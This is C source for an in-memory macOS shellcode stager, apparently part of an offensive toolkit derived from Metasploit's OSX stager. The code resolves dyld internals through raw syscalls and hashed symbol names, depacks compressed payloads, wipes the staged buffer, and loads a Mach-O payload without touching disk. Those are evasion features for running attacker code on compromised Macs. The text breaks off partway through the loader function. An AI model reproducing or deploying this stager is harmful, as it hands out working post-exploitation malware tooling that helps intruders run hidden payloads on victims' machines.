/*
 * Based on Metasploit's OSX Stager Code
 * Copyright: 2006-2026, Rapid7, Inc.
 * License: BSD-3-clause
 * https://github.com/rapid7/metasploit-framework/blob/master/external/source/shellcode/osx/stager/main.c
 *
 * NOTE: This file is intentionally "freestanding-ish" and avoids calling libc.
 * It is built into a Mach-O, then relevant segments are extracted into a flat
 * in-memory image and executed as shellcode.
 *
 * Diskless requirement:
 * - The primary load path must never write to disk (no open/write/unlink temp files).
 * - It uses dyld4's JustInTimeLoader to load a Mach-O image from memory.
 * - On x86_64, we use legacy NS* APIs with an in-memory MH_BUNDLE image.
 *   MH_DYLIB payloads are normalized to MH_BUNDLE in a private copy before
 *   NSCreateObjectFileImageFromMemory() to avoid disk-backed fallback paths.
 *
 * Platform:
 * - darwin/arm64 and darwin/amd64
 */

#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <stdbool.h>
#include <stdint.h>
#include <sys/mman.h>
#include <sys/types.h>

// Optional debug output is intentionally disabled in the embedded loader.
#define print(...) do { } while (0)
#define printf(...) do { } while (0)

struct dyld_cache_header {
  char magic[16];
  uint32_t mappingOffset;
  uint32_t mappingCount;
  uint32_t imagesOffsetOld;
  uint32_t imagesCountOld;
  uint64_t dyldBaseAddress;
  uint64_t codeSignatureOffset;
  uint64_t codeSignatureSize;
  uint64_t slideInfoOffsetUnused;
  uint64_t slideInfoSizeUnused;
  uint64_t localSymbolsOffset;
  uint64_t localSymbolsSize;
  uint8_t uuid[16];
  uint64_t cacheType;
  uint32_t branchPoolsOffset;
  uint32_t branchPoolsCount;
  uint64_t accelerateInfoAddr;
  uint64_t accelerateInfoSize;
  uint64_t imagesTextOffset;
  uint64_t imagesTextCount;
  uint64_t patchInfoAddr;
  uint64_t patchInfoSize;
  uint64_t otherImageGroupAddrUnused;
  uint64_t otherImageGroupSizeUnused;
  uint64_t progClosuresAddr;
  uint64_t progClosuresSize;
  uint64_t progClosuresTrieAddr;
  uint64_t progClosuresTrieSize;
  uint32_t platform;
  uint32_t formatVersion : 8, dylibsExpectedOnDisk : 1, simulator : 1, locallyBuiltCache : 1,
      builtFromChainedFixups : 1, padding : 20;
  uint64_t sharedRegionStart;
  uint64_t sharedRegionSize;
  uint64_t maxSlide;
  uint64_t dylibsImageArrayAddr;
  uint64_t dylibsImageArraySize;
  uint64_t dylibsTrieAddr;
  uint64_t dylibsTrieSize;
  uint64_t otherImageArrayAddr;
  uint64_t otherImageArraySize;
  uint64_t otherTrieAddr;
  uint64_t otherTrieSize;
  uint32_t mappingWithSlideOffset;
  uint32_t mappingWithSlideCount;
  uint64_t dylibsPBLStateArrayAddrUnused;
  uint64_t dylibsPBLSetAddr;
  uint64_t programsPBLSetPoolAddr;
  uint64_t programsPBLSetPoolSize;
  uint64_t programTrieAddr;
  uint32_t programTrieSize;
  uint32_t osVersion;
  uint32_t altPlatform;
  uint32_t altOsVersion;
  uint64_t swiftOptsOffset;
  uint64_t swiftOptsSize;
  uint32_t subCacheArrayOffset;
  uint32_t subCacheArrayCount;
  uint8_t symbolFileUUID[16];
  uint64_t rosettaReadOnlyAddr;
  uint64_t rosettaReadOnlySize;
  uint64_t rosettaReadWriteAddr;
  uint64_t rosettaReadWriteSize;
  uint32_t imagesOffset;
  uint32_t imagesCount;
};

struct dyld_cache_image_info {
  uint64_t address;
  uint64_t modTime;
  uint64_t inode;
  uint32_t pathFileOffset;
  uint32_t pad;
};

struct shared_file_mapping {
  uint64_t address;
  uint64_t size;
  uint64_t file_offset;
  uint32_t max_prot;
  uint32_t init_prot;
};

// Diagnostics is a C++ type in dyld. We treat it opaquely and call its
// constructor/methods via resolved function pointers.

// Stored in PrebuiltLoaders and generated on the fly by JustInTimeLoaders.
struct Region
{
  uint64_t vmOffset : 59,
           perms : 3,
           isZeroFill : 1,
           readOnlyData : 1;
  uint32_t fileOffset;
  uint32_t fileSize;
};

struct ArrayOfRegions
{
  struct Region* _elements;
  uintptr_t _allocCount;
  uintptr_t _usedCount;
};

// Newer dyld versions pass std::span<const Loader::Region> by value instead
// of a reference to dyld3::Array. A dynamic-extent span is pointer + count.
struct SpanOfRegions
{
  const struct Region* elements;
  size_t count;
};

struct ArrayOfLoaderPointers
{
  void** _elements;
  uintptr_t _allocCount;
  uintptr_t _usedCount;
};

struct SpanOfLoaderPointers
{
  void** elements;
  size_t count;
};

struct FileID
{
  uint64_t iNode;
  uint64_t modTime;
  bool isValid;
};

struct LoadChain
{
  const void* previous;
  const void* image;
};

struct LoadOptions;
typedef const void* (^Finder)(void* diag, uint64_t, const char* loadPath, const struct LoadOptions* options);
typedef void (^Missing)(const char* pathNotFound);
struct LoadOptions
{
  bool launching;
  bool staticLinkage;
  bool canBeMissing;
  bool rtldLocal;
  bool rtldNoDelete;
  bool rtldNoLoad;
  bool insertedDylib;
  bool canBeDylib;
  bool canBeBundle;
  bool canBeExecutable;
  bool forceUnloadable;
  bool useFallBackPaths;
  struct LoadChain* rpathStack;
  Finder finder;
  Missing pathNotFoundHandler;
};

struct Loaded {
  void* _allocator;
  void** elements;
  size_t size;
  size_t capacity;
};

struct DyldCacheDataConstLazyScopedWriter {
  void** _state;
  bool _wasMadeWritable;
};

// lsl::MemoryManager::lockGuard() returns an RAII guard by value. We only need
// the first word (a pointer to the underlying Lock) to call Lock::unlock().
// The actual type is a C++ class with a non-trivial destructor, so it is
// returned indirectly (sret in x8). Make this struct large enough to ensure
// the same ABI in C.
struct LockGuardRet
{
  void* lock;
  uint64_t _pad[3];
};

typedef void (*WithVMLayout_ptr)(void* ma, void* diag, void (^callback)(const void* layout));
typedef void* (*JustInTimeLoaderMake2_ptr)(void* apis, void* ma, const char* path, const struct FileID* fileId,
                                          uint64_t sliceOffset, bool willNeverUnload, bool leaveMapped, bool overridesCache,
                                          uint16_t overridesDylibIndex, const void* layout);
typedef void* (*JustInTimeLoaderMake3_ptr)(void* apis, const void* header, const char* path, const struct FileID* fileId,
                                          uint64_t sliceOffset, bool willNeverUnload, bool leaveMapped, bool overridesCache,
                                          uint16_t overridesDylibIndex);
typedef void* (*AnalyzeSegmentsLayout_ptr)(void* ma, uintptr_t* vmSpace, bool* hasZeroFill);
typedef void* (*WithRegions_ptr)(void* ma, void* callback);
typedef void (*WithRegionsSpan_ptr)(const void* header, void (^callback)(struct SpanOfRegions regions));
typedef void (*LoadDependents_ptr)(void* topLoader, void* diag, void* apis, const struct LoadOptions* lo);
typedef void (*RunInitializers_ptr)(void* topLoader, void* apis);
typedef void (*NotifyLoadSpan_ptr)(void* apis, const struct SpanOfLoaderPointers* loaders);
typedef void (*NotifyLoadArray_ptr)(void* apis, const struct ArrayOfLoaderPointers* loaders);
typedef void (*IncDlRefCount_ptr)(void* apis, void* topLoader);
typedef void (*ApplyFixups_ptr)(void* ldr, void* diag, void* apis,
                               struct DyldCacheDataConstLazyScopedWriter* dcd, bool b, void* outPairs);
typedef void* (*MemoryManager_ptr)(void);
typedef struct LockGuardRet (*LockGuard_ptr)(void* mm);
typedef void (*WriteProtect_ptr)(void* mm, bool protect);
typedef void (*LockLock_ptr)(void* lock);
typedef void (*LockUnlock_ptr)(void* lock);
typedef void (*WithProtectedStack_ptr)(void* protectedStack, void (^callback)(void));

typedef void (*DiagnosticsCtor_ptr)(void* diag);
typedef void (*DiagnosticsClearError_ptr)(void* diag);
typedef bool (*DiagnosticsHasError_ptr)(const void* diag);

// Legacy dyld API wrappers (exported by libdyld). These are stable and work
// under Rosetta for x86_64 bundles. NSLookupSymbolInModule only matches a
// symbol name; when the module exports a single default entry point the hash
// argument is treated as a symbol name by a small wrapper below.
// under Rosetta for x86_64 bundles, whereas the dyld4 internals used below are
// more fragile across versions/architectures.
typedef int (*NSCreateObjectFileImageFromMemory_ptr)(const void* mem, size_t size, void** outOFI);
typedef void* (*NSLinkModule_ptr)(void* ofi, const char* moduleName, uint32_t options);
typedef void* (*NSLookupSymbolInModule_ptr)(void* module, const char* symbolName);
typedef void* (*NSAddressOfSymbol_ptr)(void* symbol);
typedef bool (*NSDestroyObjectFileImage_ptr)(void* ofi);

static void* syscall_mmap(void* addr, uint64_t length, int prot, int flags, int fd, uint64_t offset);
static int syscall_mprotect(void* addr, uint64_t length, int prot);

#define BEIGNET_FLAG_SKIP_DYLD_REGISTRATION 0x1u

// FNV-1a 64-bit. Symbol and path lookups compare precomputed hashes instead of
// embedding literal names in the loader image.
#define FNV1A64_OFFSET_BASIS 0xcbf29ce484222325ULL
#define FNV1A64_PRIME 0x100000001b3ULL

static uint64_t fnv1a64_cstr(const char* s)
{
  uint64_t h = FNV1A64_OFFSET_BASIS;
  while (*s != '\0') {
    h ^= (uint8_t)(unsigned char)*s++;
    h *= FNV1A64_PRIME;
  }
  return h;
}

// Hash of a fixed 16-byte Mach-O name field (segname/sectname are 16 bytes,// zero padded, and not guaranteed NUL-terminated).
static uint64_t fnv1a64_fixed16(const char* s16)
{
  uint64_t h = FNV1A64_OFFSET_BASIS;
  const unsigned char* p = (const unsigned char*)s16;
  for (int i = 0; i < 16; i++) {
    h ^= p[i];
    h *= FNV1A64_PRIME;
  }
  return h;
}

static void* memcpy2(void* dest, const void* src, size_t len)
{
  char* d = dest;
  const char* s = src;
  while (len--) {
    *d++ = *s++;
  }
  return dest;
}

static void wipe_memory(void* dest, uint64_t len)
{
  volatile char* d = (volatile char*)dest;
  while (len--) {
    *d++ = 0;
  }
}

// The staged payload lives in the caller's shellcode mapping, which is usually
// mapped read-only+exec. Make only the pages holding the payload writable,
// zero them, then restore the original protection. Page-granular so pages
// shared with already-executed code are never touched beyond mprotect.
static void wipe_staged_buffer(uint64_t base, uint64_t len)
{
  if (len == 0) {
    return;
  }
  uint64_t end = base + len;
  uint64_t pageStart = base & ~(uint64_t)0xfff;
  uint64_t pageEnd = (end + 0xfff) & ~(uint64_t)0xfff;
  if (pageEnd <= pageStart) {
    return;
  }
  uint64_t pageLen = pageEnd - pageStart;
  if (syscall_mprotect((void*)pageStart, pageLen, PROT_READ | PROT_WRITE) != 0) {
    return;
  }
  wipe_memory((void*)base, end - base);
  (void)syscall_mprotect((void*)pageStart, pageLen, PROT_READ | PROT_EXEC);
}

static bool prepare_ns_memory_image(const void* src, uint64_t srcLen, void** outImage, uint64_t* outLen)
{
  if (!src || !outImage || !outLen || srcLen < sizeof(struct mach_header_64)) {
    return false;
  }

  void* copy = syscall_mmap(0, srcLen, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
  if (copy == (void*)-1 || copy == 0) {
    return false;
  }
  memcpy2(copy, src, (size_t)srcLen);

  struct mach_header_64* mh = (struct mach_header_64*)copy;
  if (mh->magic != MH_MAGIC_64) {
    return false;
  }
  if (mh->sizeofcmds > srcLen || (uint64_t)sizeof(*mh) + (uint64_t)mh->sizeofcmds > srcLen) {
    return false;
  }

  struct load_command* lc = (struct load_command*)((char*)mh + sizeof(*mh));
  uint64_t cmdBytes = mh->sizeofcmds;
  bool sawIDDylib = false;
  while (cmdBytes >= sizeof(struct load_command)) {
    if (lc->cmdsize < sizeof(struct load_command) || lc->cmdsize > cmdBytes) {
      return false;
    }
    if (lc->cmd == LC_ID_DYLIB) {
      sawIDDylib = true;
      lc->cmd = LC_LAZY_LOAD_DYLIB;
    }
    cmdBytes -= lc->cmdsize;
    lc = (struct load_command*)((char*)lc + lc->cmdsize);
  }
  if (cmdBytes != 0) {
    return false;
  }

  if (mh->filetype == MH_DYLIB) {
    mh->filetype = MH_BUNDLE;
    (void)sawIDDylib;
  } else if (mh->filetype != MH_BUNDLE) {
    return false;
  }

  *outImage = copy;
  *outLen = srcLen;
  return true;
}

/*
 * aPLib compression library  -  the smaller the better :)
 *
 * C safe depacker (based on internal/stager/aplib/src/depacks.c)
 *
 * Copyright (c) 1998-2014 Joergen Ibsen
 * All Rights Reserved
 *
 * http://www.ibsensoftware.com/
 */

#ifndef APLIB_ERROR
#define APLIB_ERROR ((unsigned int) (-1))
#endif

struct APDSSTATE {
  const unsigned char* source;
  unsigned int srclen;
  unsigned char* destination;
  unsigned int dstlen;
  unsigned int tag;
  unsigned int bitcount;
};

static int aP_getbit_safe(struct APDSSTATE* ud, unsigned int* result)
{
  unsigned int bit;

  /* check if tag is empty */
  if (!ud->bitcount--) {
    if (!ud->srclen--) {
      return 0;
    }

    /* load next tag */
    ud->tag = *ud->source++;
    ud->bitcount = 7;
  }

  /* shift bit out of tag */
  bit = (ud->tag >> 7) & 0x01;
  ud->tag <<= 1;

  *result = bit;

  return 1;
}

static int aP_getgamma_safe(struct APDSSTATE* ud, unsigned int* result)
{
  unsigned int bit;
  unsigned int v = 1;

  /* input gamma2-encoded bits */
  do {
    if (!aP_getbit_safe(ud, &bit)) {
      return 0;
    }

    if (v & 0x80000000) {
      return 0;
    }

    v = (v << 1) + bit;

    if (!aP_getbit_safe(ud, &bit)) {
      return 0;
    }
  } while (bit);

  *result = v;

  return 1;
}

static unsigned int aP_depack_safe(const void* source, unsigned int srclen, void* destination, unsigned int dstlen)
{
  struct APDSSTATE ud;
  unsigned int offs, len, R0, LWM, bit;
  int done;
  int i;

  if (!source || !destination) {
    return APLIB_ERROR;
  }

  ud.source = (const unsigned char*)source;
  ud.srclen = srclen;
  ud.destination = (unsigned char*)destination;
  ud.dstlen = dstlen;
  ud.bitcount = 0;

  R0 = (unsigned int)-1;
  LWM = 0;
  done = 0;

  /* first byte verbatim */
  if (!ud.srclen-- || !ud.dstlen--) {
    return APLIB_ERROR;
  }
  *ud.destination++ = *ud.source++;

  /* main decompression loop */
  while (!done) {
    if (!aP_getbit_safe(&ud, &bit)) {
      return APLIB_ERROR;
    }

    if (bit) {
      if (!aP_getbit_safe(&ud, &bit)) {
        return APLIB_ERROR;
      }

      if (bit) {
        if (!aP_getbit_safe(&ud, &bit)) {
          return APLIB_ERROR;
        }

        if (bit) {
          offs = 0;

          for (i = 4; i; i--) {
            if (!aP_getbit_safe(&ud, &bit)) {
              return APLIB_ERROR;
            }
            offs = (offs << 1) + bit;
          }

          if (offs) {
            if (offs > (dstlen - ud.dstlen)) {
              return APLIB_ERROR;
            }

            if (!ud.dstlen--) {
              return APLIB_ERROR;
            }

            *ud.destination = *(ud.destination - offs);
            ud.destination++;
          } else {
            if (!ud.dstlen--) {
              return APLIB_ERROR;
            }

            *ud.destination++ = 0x00;
          }

          LWM = 0;
        } else {
          if (!ud.srclen--) {
            return APLIB_ERROR;
          }

          offs = *ud.source++;

          len = 2 + (offs & 0x0001);

          offs >>= 1;

          if (offs) {
            if (offs > (dstlen - ud.dstlen)) {
              return APLIB_ERROR;
            }

            if (len > ud.dstlen) {
              return APLIB_ERROR;
            }

            ud.dstlen -= len;

            for (; len; len--) {
              *ud.destination = *(ud.destination - offs);
              ud.destination++;
            }
          } else {
            done = 1;
          }

          R0 = offs;
          LWM = 1;
        }
      } else {
        if (!aP_getgamma_safe(&ud, &offs)) {
          return APLIB_ERROR;
        }

        if ((LWM == 0) && (offs == 2)) {
          offs = R0;

          if (!aP_getgamma_safe(&ud, &len)) {
            return APLIB_ERROR;
          }

          if (offs > (dstlen - ud.dstlen)) {
            return APLIB_ERROR;
          }

          if (len > ud.dstlen) {
            return APLIB_ERROR;
          }

          ud.dstlen -= len;

          for (; len; len--) {
            *ud.destination = *(ud.destination - offs);
            ud.destination++;
          }
        } else {
          if (LWM == 0) {
            offs -= 3;
          } else {
            offs -= 2;
          }

          if (offs > 0x00fffffe) {
            return APLIB_ERROR;
          }

          if (!ud.srclen--) {
            return APLIB_ERROR;
          }

          offs <<= 8;
          offs += *ud.source++;

          if (!aP_getgamma_safe(&ud, &len)) {
            return APLIB_ERROR;
          }

          if (offs >= 32000) {
            len++;
          }
          if (offs >= 1280) {
            len++;
          }
          if (offs < 128) {
            len += 2;
          }

          if (offs > (dstlen - ud.dstlen)) {
            return APLIB_ERROR;
          }

          if (len > ud.dstlen) {
            return APLIB_ERROR;
          }

          ud.dstlen -= len;

          for (; len; len--) {
            *ud.destination = *(ud.destination - offs);
            ud.destination++;
          }

          R0 = offs;
        }

        LWM = 1;
      }
    } else {
      if (!ud.srclen-- || !ud.dstlen--) {
        return APLIB_ERROR;
      }
      *ud.destination++ = *ud.source++;
      LWM = 0;
    }
  }

  return (unsigned int)(ud.destination - (unsigned char*)destination);
}

#define APLIB_SAFE_TAG 0x32335041u /* 'AP32' */
#define APLIB_SAFE_HEADER_MIN 24u

struct aplib_safe_header
{
  uint32_t tag;
  uint32_t header_size;
  uint32_t packed_size;
  uint32_t packed_crc;
  uint32_t orig_size;
  uint32_t orig_crc;
};

static uint64_t syscall_shared_region_check_np()
{
  long shared_region_check_np = 0x2000126; // #294
  uint64_t address = 0;
  uint64_t ret = 0;
  unsigned int carry = 0;
#ifdef __aarch64__
  __asm__ volatile(
      "mov x16, %2;\n"
      "mov x0, %3;\n"
      "svc #0;\n"
      "mov %0, x0;\n"
      "cset %w1, cs;\n"
      : "=r"(ret), "=r"(carry)
      : "r"(shared_region_check_np), "r"(&address)
      : "x16", "x0", "memory");
#elif defined(__x86_64__)
  unsigned char cflag = 0;
  ret = (uint64_t)shared_region_check_np;
  __asm__ volatile(
      "syscall;\n"
      "setc %b0;\n"
      : "=q"(cflag), "+a"(ret)
      : "D"(&address)
      : "rcx", "r11", "memory");
  carry = cflag;
#else
  (void)shared_region_check_np;
#endif
  if (carry != 0 || ret != 0) {
    return 0;
  }
  return address;
}

static void* syscall_mmap(void* addr, uint64_t length, int prot, int flags, int fd, uint64_t offset)
{
  uint64_t mmap_num = 0x20000c5; // #197
  uint64_t ret = (uint64_t)-1;
  unsigned int carry = 0;
#ifdef __aarch64__
  __asm__ volatile(
      "mov x16, %2;\n"
      "mov x0, %3;\n"
      "mov x1, %4;\n"
      "mov x2, %5;\n"
      "mov x3, %6;\n"
      "mov x4, %7;\n"
      "mov x5, %8;\n"
      "svc #0;\n"
      "mov %0, x0;\n"
      "cset %w1, cs;\n"
      : "=r"(ret), "=r"(carry)
      : "r"(mmap_num), "r"(addr), "r"(length), "r"((uint64_t)prot), "r"((uint64_t)flags), "r"((uint64_t)fd), "r"(offset)
      : "x16", "x0", "x1", "x2", "x3", "x4", "x5", "memory");
#elif defined(__x86_64__)
  unsigned char cflag = 0;
  register uint64_t r10 __asm__("r10") = (uint64_t)flags;
  register uint64_t r8 __asm__("r8") = (uint64_t)fd;
  register uint64_t r9 __asm__("r9") = offset;
  ret = mmap_num;
  __asm__ volatile(
      "syscall;\n"
      "setc %b0;\n"
      : "=q"(cflag), "+a"(ret)
      : "D"(addr), "S"(length), "d"((uint64_t)prot), "r"(r10), "r"(r8), "r"(r9)
      : "rcx", "r11", "memory");
  carry = cflag;
#else
  (void)addr;
  (void)length;
  (void)prot;
  (void)flags;
  (void)fd;
  (void)offset;
  return (void*)-1;
#endif
  if (carry != 0) {
    return (void*)-1;
  }
  return (void*)(uintptr_t)ret;
}

static int syscall_vm_call(uint64_t syscall_number, void* addr, uint64_t length, int prot)
{
  uint64_t ret = (uint64_t)-1;
  unsigned int carry = 0;
#ifdef __aarch64__
  __asm__ volatile(
      "mov x16, %2;\n"
      "mov x0, %3;\n"
      "mov x1, %4;\n"
      "mov x2, %5;\n"
      "svc #0;\n"
      "mov %0, x0;\n"
      "cset %w1, cs;\n"
      : "=r"(ret), "=r"(carry)
      : "r"(syscall_number), "r"(addr), "r"(length), "r"((uint64_t)prot)
      : "x16", "x0", "x1", "x2", "memory");
#elif defined(__x86_64__)
  unsigned char cflag = 0;
  ret = syscall_number;
  __asm__ volatile(
      "syscall;\n"
      "setc %b0;\n"
      : "=q"(cflag), "+a"(ret)
      : "D"(addr), "S"(length), "d"((uint64_t)prot)
      : "rcx", "r11", "memory");
  carry = cflag;
#else
  (void)addr;
  (void)length;
  (void)prot;
  return -1;
#endif
  if (carry != 0) {
    return -1;
  }
  return (int)ret;
}

static int syscall_mprotect(void* addr, uint64_t length, int prot)
{
  return syscall_vm_call(0x200004a, addr, length, prot); // #74
}

static int syscall_munmap(void* addr, uint64_t length)
{
  return syscall_vm_call(0x2000049, addr, length, 0); // #73 (two arguments)
}

static void* find_symbol(uint64_t base, uint64_t symbolHash, uint64_t offset)
{
  struct segment_command_64 *sc, *linkedit, *text;
  struct load_command* lc;
  struct symtab_command* symtab;
  struct nlist_64* nl;

  char* strtab;
  symtab = 0;
  linkedit = 0;
  text = 0;

  lc = (struct load_command*)(base + sizeof(struct mach_header_64));
  for (int i = 0; i < ((struct mach_header_64*)base)->ncmds; i++) {
    if (lc->cmd == LC_SYMTAB) {
      symtab = (struct symtab_command*)lc;
    } else if (lc->cmd == LC_SEGMENT_64) {
      sc = (struct segment_command_64*)lc;
      char* segname = ((struct segment_command_64*)lc)->segname;
      if (fnv1a64_fixed16(segname) == 0x93dd45ca2f420af3ULL /* "__LINKEDIT" */) {
        linkedit = sc;
      } else if (fnv1a64_fixed16(segname) == 0xd30aad1d86838784ULL /* "__TEXT" */) {
        text = sc;
      }
    }
    lc = (struct load_command*)((unsigned long)lc + lc->cmdsize);
  }

  if (!linkedit || !symtab || !text) {
    return 0;
  }

  unsigned long file_slide = linkedit->vmaddr - text->vmaddr - linkedit->fileoff;
  strtab = (char*)(base + file_slide + symtab->stroff);

  nl = (struct nlist_64*)(base + file_slide + symtab->symoff);
  for (int i = 0; i < symtab->nsyms; i++) {
    char* name = strtab + nl[i].n_un.n_strx;
    if (fnv1a64_cstr(name) == symbolHash) {
      if (nl[i].n_value == 0) {
        continue;
      }
      return (void*)(nl[i].n_value + offset);
    }
  }

  return 0;
}

static void* find_section(uint64_t base, uint64_t segHash, uint64_t sectHash, uint64_t slide)
{
  struct mach_header_64* mh = (struct mach_header_64*)base;
  struct load_command* lc = (struct load_command*)(base + sizeof(*mh));
  for (uint32_t i = 0; i < mh->ncmds; i++) {
    if (lc->cmd == LC_SEGMENT_64) {
      struct segment_command_64* seg = (struct segment_command_64*)lc;
      if (fnv1a64_fixed16(seg->segname) == segHash) {
        struct section_64* sect = (struct section_64*)((char*)seg + sizeof(*seg));
        for (uint32_t j = 0; j < seg->nsects; j++) {
          if (fnv1a64_fixed16(sect->sectname) == sectHash) {
            return (void*)(sect->addr + slide);
          }
          sect++;
        }
      }
    }
    lc = (struct load_command*)((char*)lc + lc->cmdsize);
  }
  return 0;
}

static uint64_t find_cache_image(uint64_t shared_region_start, const struct dyld_cache_header* header, uint64_t wantPathHash, uint64_t slide)
{
  uint32_t imagesCount = header->imagesCountOld;
  if (imagesCount == 0) {
    imagesCount = header->imagesCount;
  }
  uint32_t imagesOffset = header->imagesOffsetOld;
  if (imagesOffset == 0) {
    imagesOffset = header->imagesOffset;
  }
  struct dyld_cache_image_info* img = (struct dyld_cache_image_info*)((char*)header + imagesOffset);
  for (uint32_t i = 0; i < imagesCount; i++) {
    const char* path = (const char*)shared_region_start + img[i].pathFileOffset;
    if (fnv1a64_cstr(path) == wantPathHash) {
      return img[i].address + slide;
    }
  }
  return 0;
}

static bool enter_writable_dyld_state(void* mm, LockGuard_ptr lockGuard, WriteProtect_ptr writeProtect, LockUnlock_ptr unlockFunc)
{
  if (!mm || !lockGuard || !writeProtect || !unlockFunc) {
    return false;
  }
  struct LockGuardRet guard = lockGuard(mm);
  uint64_t* counter = (uint64_t*)((char*)mm + 0x18);
  uint64_t c = *counter;
  if (c == 0) {
    writeProtect(mm, false);
    c = *counter;
  }
  *counter = c + 1;
  unlockFunc(guard.lock);
  return true;
}

static void exit_writable_dyld_state(void* mm, LockGuard_ptr lockGuard, WriteProtect_ptr writeProtect, LockUnlock_ptr unlockFunc)
{
  if (!mm || !lockGuard || !writeProtect || !unlockFunc) {
    return;
  }
  struct LockGuardRet guard = lockGuard(mm);
  uint64_t* counter = (uint64_t*)((char*)mm + 0x18);
  uint64_t c = *counter;
  if (c != 0) {
    c = c - 1;
    *counter = c;
    if (c == 0) {
      writeProtect(mm, true);
    }
  }
  unlockFunc(guard.lock);
}

static bool enter_writable_dyld_state_lock(void* mm, LockLock_ptr lockFunc, WriteProtect_ptr writeProtect, LockUnlock_ptr unlockFunc)
{
  if (!mm || !lockFunc || !writeProtect || !unlockFunc) {
    return false;
  }
  lockFunc(mm);
  uint64_t* counter = (uint64_t*)((char*)mm + 0x18);
  uint64_t c = *counter;
  if (c == 0) {
    writeProtect(mm, false);
    c = *counter;
  }
  *counter = c + 1;
  unlockFunc(mm);
  return true;
}

static void exit_writable_dyld_state_lock(void* mm, LockLock_ptr lockFunc, WriteProtect_ptr writeProtect, LockUnlock_ptr unlockFunc)
{
  if (!mm || !lockFunc || !writeProtect || !unlockFunc) {
    return;
  }
  lockFunc(mm);
  uint64_t* counter = (uint64_t*)((char*)mm + 0x18);
  uint64_t c = *counter;
  if (c != 0) {
    c = c - 1;
    *counter = c;
    if (c == 0) {
      writeProtect(mm, true);
    }
  }
  unlockFunc(mm);
}

__attribute__((used, noinline)) int beignet_loader(void* buffer_ro, uint64_t buffer_size, uint64_t entry_symbol_hash, uint64_t flags)
{
  if (buffer_ro == 0 || buffer_size == 0 || entry_symbol_hash == 0) {
    return 1;
  }

  uint64_t shared_region_start = syscall_shared_region_check_np();
  if (shared_region_start == 0) {
    return 2;
  }

  struct dyld_cache_header* header = (void*)shared_region_start;
  struct shared_file_mapping* sfm = (struct shared_file_mapping*)((char*)header + header->mappingOffset);

  uint32_t imagesCount = header->imagesCountOld;
  if (imagesCount == 0) {
    imagesCount = header->imagesCount;
  }
  uint32_t imagesOffset = header->imagesOffsetOld;
  if (imagesOffset == 0) {
    imagesOffset = header->imagesOffset;
  }
  if (imagesCount == 0 || imagesOffset == 0) {
    return 2;
  }

  // Slide between the on-disk/shared-cache VM addresses and this process' mapping.
  uint64_t slide = (uint64_t)header - sfm->address;

  uint64_t libdyld = find_cache_image(shared_region_start, header, 0x66fd463a4aaf50f3ULL /* "/usr/lib/system/libdyld.dylib" */, slide);
  if (libdyld == 0) {
    return 2;
  }
  uint64_t dyld = find_cache_image(shared_region_start, header, 0xd238a6b6880ec5eeULL /* "/usr/lib/dyld" */, slide);
  if (dyld == 0) {
    return 2;
  }

  // libdyld provides a pointer to RuntimeState/APIs in a tiny section.
  void* apis_sec = find_section(libdyld, 0x720a80e2bc8ca764ULL /* "__TPRO_CONST" */, 0x9654fe92d2a3e708ULL /* "__dyld_apis" */, slide);
  if (!apis_sec) {
    return 3;
  }
  void* apis = *(void**)apis_sec;
  if (!apis) {
    return 3;
  }

  uint64_t buffer = (uint64_t)buffer_ro;
  uint64_t bufferLen = buffer_size;
  void* depackedMapping = 0;
  uint64_t depackedLen = 0;

  // If the staged buffer is aPLib safe-packed ("AP32"), depack it before
  // handing it to dyld.
  if (bufferLen >= APLIB_SAFE_HEADER_MIN) {
    const struct aplib_safe_header* hdr = (const struct aplib_safe_header*)(uintptr_t)buffer;
    if (hdr->tag == APLIB_SAFE_TAG) {
      uint64_t headerSize = (uint64_t)hdr->header_size;
      uint64_t packedSize = (uint64_t)hdr->packed_size;
      uint64_t origSize = (uint64_t)hdr->orig_size;

      if (headerSize < APLIB_SAFE_HEADER_MIN || headerSize > bufferLen) {
        return 14;
      }
      if (packedSize == 0 || packedSize > (bufferLen - headerSize)) {
        return 14;
      }
      if (origSize == 0) {
        return 14;
      }

      void* depacked = syscall_mmap(0, origSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
      if (depacked == (void*)-1 || depacked == 0) {
        return 15;
      }
      const void* packedData = (const void*)(uintptr_t)(buffer + headerSize);
      unsigned int outlen = aP_depack_safe(packedData, (unsigned int)packedSize, depacked, (unsigned int)origSize);
      if (outlen != (unsigned int)origSize) {
        return 15;
      }

      buffer = (uint64_t)(uintptr_t)depacked;
      bufferLen = origSize;
      depackedMapping = depacked;
      depackedLen = origSize;
      // The packed bytes are no longer needed once the image is depacked.
      wipe_staged_buffer((uint64_t)buffer_ro, buffer_size);
    }
  }

#if defined(__x86_64__)
  // x86_64 path: always use NS* in-memory loading. For MH_DYLIB, normalize to
  // MH_BUNDLE first to keep loading memory-only.
  NSCreateObjectFileImageFromMemory_ptr NSCreateObjectFileImageFromMemory_func =
      (NSCreateObjectFileImageFromMemory_ptr)find_symbol(libdyld, 0x4998a508a7607c86ULL /* "_NSCreateObjectFileImageFromMemory" */, slide);
  NSLinkModule_ptr NSLinkModule_func = (NSLinkModule_ptr)find_symbol(libdyld, 0x94a31c1517dd2b65ULL /* "_NSLinkModule" */, slide);
  NSLookupSymbolInModule_ptr NSLookupSymbolInModule_func =
      (NSLookupSymbolInModule_ptr)find_symbol(libdyld, 0xfe333c65446dfe64ULL /* "_NSLookupSymbolInModule" */, slide);
  NSAddressOfSymbol_ptr NSAddressOfSymbol_func = (NSAddressOfSymbol_ptr)find_symbol(libdyld, 0x1f66b5a25dd47a1aULL /* "_NSAddressOfSymbol" */, slide);
  NSDestroyObjectFileImage_ptr NSDestroyObjectFileImage_func =
      (NSDestroyObjectFileImage_ptr)find_symbol(libdyld, 0xa90102f76df88f05ULL /* "_NSDestroyObjectFileImage" */, slide);

  if (!NSCreateObjectFileImageFromMemory_func || !NSLinkModule_func || !NSLookupSymbolInModule_func || !NSAddressOfSymbol_func ||
      !NSDestroyObjectFileImage_func) {
    return 4;
  }

  void* nsImage = 0;
  uint64_t nsImageLen = 0;
  if (!prepare_ns_memory_image((const void*)(uintptr_t)buffer, bufferLen, &nsImage, &nsImageLen)) {
    return 16;
  }

  void* ofi = 0;
  int ofiRc = NSCreateObjectFileImageFromMemory_func((const void*)nsImage, (size_t)nsImageLen, &ofi);
  if (ofiRc != 1 || !ofi) {
    return 16;
  }

  // NSLINKMODULE_OPTION_RETURN_ON_ERROR (0x4)
  void* module = NSLinkModule_func(ofi, "m", 0x4);
  if (!module) {
